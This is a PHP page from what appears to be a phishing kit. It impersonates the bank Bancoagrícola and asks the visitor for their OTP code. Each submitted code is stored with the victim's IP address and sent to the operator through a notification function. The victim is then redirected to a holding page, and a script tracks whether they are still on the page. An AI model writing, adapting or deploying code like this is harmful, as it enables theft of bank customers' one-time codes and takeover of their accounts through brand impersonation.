<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En código OTP',
        'destino' => 'otp',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$mensajeErrorOtp = 'El código OTP ingresado no es válido. Inténtalo nuevamente.';
$errorOtp = (isset($_GET['error']) && $_GET['error'] === '1');

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $otpIngresado = trim((string)($_POST['otp'] ?? ''));
    if ($otpIngresado === '') {
        $errorOtp = true;
        guardarSesiones($sesiones);
    } else {
        $s['otp'] = $otpIngresado;
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '📲 Código OTP enviado por el usuario',
            'Nuevo código OTP recibido',
            'carga'
        );

        header('Location: carga.php?sid=' . urlencode($sid));
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$actionUrl = 'otp.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Código OTP — Bancoagrícola</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <link href="https://fonts.googleapis.com/css2?family=Mulish:wght@600;700&amp;family=Instrument+Sans:wght@400;500;600;700&amp;display=swap" rel="stylesheet">
</head>
<body class="bg-white sm:bg-[#F7F7F7] text-[#2C2A29] antialiased" style="font-family: 'Instrument Sans', sans-serif;">
  <main class="min-h-screen w-full flex flex-col sm:items-center sm:justify-center sm:p-6">
    <div class="w-full min-h-screen sm:min-h-[640px] sm:max-w-[440px] bg-white sm:rounded-2xl sm:shadow-md flex flex-col justify-between overflow-hidden">
      <div class="flex flex-col">
        <header class="w-full px-6 pt-6 pb-3 flex items-center justify-center">
          <span class="text-[22px] font-bold tracking-tight" style="font-family: 'Mulish', sans-serif;">Bancoagrícola</span>
        </header>

        <div class="px-6 pt-2 pb-4 text-center">
          <h1 class="text-[18px] font-bold" style="font-family: 'Mulish', sans-serif;">Verificación OTP</h1>
          <p class="text-[14px] text-[#595959] mt-1">Ingresa el código OTP para continuar.</p>
        </div>

        <p class="<?php echo $errorOtp ? '' : 'hidden'; ?> px-6 text-center text-[13px] text-[#BA1A1A]">
          <?php echo htmlspecialchars($mensajeErrorOtp, ENT_QUOTES, 'UTF-8'); ?>
        </p>
      </div>

      <form action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" class="w-full px-6 py-6 flex flex-col gap-5">
        <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">

        <label class="flex flex-col w-full gap-1.5">
          <span class="text-[14px] text-[#595959]">Código OTP</span>
          <input type="text" name="otp" inputmode="numeric" autocomplete="one-time-code" required class="w-full bg-transparent border-0 border-b border-[#767676] px-0 py-2 text-[16px] tracking-widest text-[#2C2A29] focus:ring-0 focus:border-b-2 focus:border-[#2C2A29]">
        </label>

        <div class="pt-4">
          <button type="submit" class="w-full rounded-full bg-[#FDDA24] hover:bg-[#E6C500] text-[#221B00] py-3.5 px-6 text-[15px] font-bold uppercase tracking-wide cursor-pointer">
            CONTINUAR
          </button>
        </div>
      </form>
    </div>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body>
</html>